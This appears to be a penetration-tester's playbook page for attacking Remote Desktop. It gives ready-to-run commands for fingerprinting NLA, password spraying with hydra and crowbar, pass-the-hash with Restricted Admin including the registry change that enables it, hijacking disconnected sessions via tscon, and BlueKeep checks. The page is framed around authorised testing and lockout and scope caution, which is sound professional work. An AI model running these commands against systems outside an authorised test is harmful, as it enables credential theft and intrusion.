> **Purpose:** RDP is a desktop, not a shell. Treat it as a credential-validation channel first: one successful logon proves the account, reveals its group membership, and gives you a GUI for proof capture. Spray only after reading the lockout policy, and prefer pass-the-hash or a non-graphical fallback when the desktop is slow or filtered.

## Detect RDP

### Step 01 — Confirm the listener and its security layer

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -Pn -p3389 <TARGET_IP>
nmap -p3389 --script rdp-enum-encryption <TARGET_IP>
nmap -p3389 --script rdp-ntlm-info <TARGET_IP>
nmap -p3389 --script rdp-enum-encryption,rdp-ntlm-info <TARGET_IP>
```

**Look for:** `3389/tcp open`, the security layer (`RDP`, `TLS`, `NLA`), and the NetBIOS/DNS/domain strings from `rdp-ntlm-info`.
**Decision:** NLA required → use the domain form in Step 04. NLA optional → older clients may connect with `rdesktop`.
**Next:** Step 02.
**Common mistake:** treating a `credSSP` error as a bad password. It usually means NLA negotiation failed, not that the credential is wrong.
**Evidence:** the encryption and NTLM-info output.

### Step 02 — Read the pre-auth leak

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
nmap -p3389 --script rdp-ntlm-info <TARGET_IP>
nmap -p3389 --script rdp-vuln-ms12-020 <TARGET_IP>
```

**Look for:** the computer name, DNS domain, forest, and OS build — all before authentication.
**Decision:** the domain name is new → feed it to AD enumeration. The build is old → check BlueKeep in Step 07.
**Next:** Step 03.
**Common mistake:** ignoring the pre-auth hostname. It often reveals the naming convention you need for usernames.
**Evidence:** the NTLM-info block.

## Anonymous access

### Step 03 — Spray without locking accounts

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** read the domain password policy first (Passwords page). `crowbar` is not installed on the audit host; use the `hydra` equivalent or install it.

```bash
cat <USERLIST>
crowbar -b rdp -s <TARGET_IP>/32 -U <USERLIST> -c 'password123'
crowbar -b rdp -s <TARGET_IP>/32 -u administrator -C <WORDLIST>
hydra -L <USERLIST> -p 'password123' <TARGET_IP> rdp -t 1
hydra -l administrator -P <WORDLIST> <TARGET_IP> rdp -t 1
```

**Look for:** one valid pair and the response time difference between a bad password and a locked account.
**Decision:** a hit → Step 04. Lockout threshold is low → stop after one attempt per account.
**Next:** Step 04.
**Common mistake:** running hydra with its default thread count. RDP spraying locks accounts faster than almost any other protocol.
**Evidence:** the policy you respected, the attempt count, and the valid pair.

### Step 04 — Connect with xfreerdp

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /cert:ignore +clipboard
xfreerdp /v:<TARGET_IP> /u:<DOMAIN>\\<USERNAME> /p:'<PASSWORD>' /cert:ignore /dynamic-resolution /drive:share,/tmp
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /sec:nla /cert:ignore
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /admin
```

**Look for:** a desktop session as the account, and the drive redirection appearing as `\\tsclient\share`.
**Decision:** desktop reached → capture proof and enumerate. `credSSP` or NLA error → try `/sec:tls` or update FreeRDP.
**Next:** local enumeration from the desktop.
**Common mistake:** concluding the credential is bad because RDP refused it. Test the same account over SMB or WinRM first.
**Evidence:** a screenshot showing the desktop and host identity, plus `whoami` in a terminal.

## Exploit

### Step 05 — Pass the hash with Restricted Admin

**Priority:** Advanced · **Run on:** Kali and Windows · **Status:** Documented

```bash
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /pth:<NTHASH> /restricted-admin /cert:ignore
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /pth:<NTHASH> /cert:ignore
```

**Look for:** a desktop opened with the NT hash instead of a password.
**Decision:** works → the hash is enough for interactive access. `Restricted Admin` disabled → you need the registry change on the target or another protocol.
**Next:** proof capture.
**Common mistake:** pasting a full `LM:NT` pair into `/pth:`. The flag expects the 32-hex NT hash only.
**Evidence:** the command with the hash redacted and the resulting session.

### Step 06 — Hijack a disconnected session

**Priority:** Advanced · **Run on:** Windows · **Status:** Documented

**Prerequisites:** SYSTEM on the target and an existing session ID from `query user`.

```bash
query user
qwinsta
tscon 2 /dest:rdp-tcp#13
sc.exe create sessionhijack binpath= "cmd.exe /c tscon 2 /dest:rdp-tcp#13"
net start sessionhijack
sc.exe delete sessionhijack
```

**Look for:** a session that changes state to `Active` under your connection.
**Decision:** hijack succeeds → you are in the other user's desktop. `Access denied` → you are not SYSTEM.
**Next:** proof capture.
**Common mistake:** leaving the temporary service installed. Delete it immediately after the hijack.
**Evidence:** the session table before and after, and the service cleanup.

### Step 07 — Check BlueKeep without crashing the host

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** only run the scanner/check module first. The exploit module can blue-screen an unpatched target; never fire it without an explicit scope decision.

```bash
msfconsole -q -x 'use auxiliary/scanner/rdp/cve_2019_0708_bluekeep; set RHOSTS <TARGET_IP>; run; exit'
msfconsole -q -x 'use exploit/windows/rdp/cve_2019_0708_bluekeep_rce; set RHOSTS <TARGET_IP>; check; exit'
python3 bluekeep_check.py <TARGET_IP>
```

**Look for:** `The target is vulnerable` from the check module, and a Windows 7 / Server 2008 R2 build.
**Decision:** vulnerable and in scope → discuss the risk before running the exploit. Patched → stop.
**Next:** only with authorisation, the exploit module.
**Common mistake:** treating a vulnerable check as permission to exploit. BlueKeep is unstable and can take the host down.
**Evidence:** the check output and the OS build.

### Step 08 — Fall back to a non-graphical channel

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -p5985,5986 <TARGET_IP>
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>'
impacket-wmiexec <DOMAIN>/<USERNAME>:'<PASSWORD>'@<TARGET_IP>
```

**Look for:** WinRM or WMI answering when RDP is filtered or too slow.
**Decision:** WinRM opens → use the WinRM page. Only WMI works → wmiexec gives command execution without a desktop.
**Next:** the WinRM page or local enumeration.
**Common mistake:** forcing a GUI over a high-latency pivot. A shell is faster and captures proof just as well.
**Evidence:** the protocol that worked and the command output.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 3389 open | Fingerprint NLA (Step 01) | Assume a credential is valid |
| NLA required | Domain logon form (Step 04) | Blame the password on `credSSP` |
| Lockout threshold low | One attempt per account (Step 03) | Use hydra defaults |
| Valid credential | xfreerdp (Step 04) | Skip SMB/WinRM validation |
| NT hash only | Restricted Admin (Step 05) | Paste `LM:NT` into `/pth:` |
| Old Windows build | BlueKeep check (Step 07) | Run the exploit without scope approval |
| RDP unusable | WinRM or WMI (Step 08) | Fight a laggy desktop |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `credSSP` error | NLA negotiation | `/cert:ignore`, `/sec:tls`, or update FreeRDP |
| `Account restrictions` | User lacks RDP rights | Add to Remote Desktop Users or use another account |
| Black screen after login | Session or driver issue | Reconnect with `/dynamic-resolution` |
| `ERRCONNECT_CONNECT_TRANSPORT_FAILED` | Port filtered or wrong host | Re-scan 3389 |
| Hydra locks accounts | Too many threads | `-t 1`, one password per account |

## Evidence

- The NLA posture and pre-auth host/domain leak.
- The account and protocol that worked.
- A desktop screenshot showing host identity and `whoami`.
- For pass-the-hash: the account and the fact that no plaintext was used.
- For BlueKeep: the check result, not just the exploit attempt.

## References

- `man xfreerdp`, `man hydra`, `crowbar -h`.
- BlueKeep CVE-2019-0708: <https://nvd.nist.gov/vuln/detail/CVE-2019-0708>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the local `xfreerdp` and `rdesktop` help output. `crowbar` is not installed on the audit host. No RDP target was contacted, so every step is **Documented**. Pass-the-hash, session hijacking, and BlueKeep are configuration dependent and marked **Advanced**.
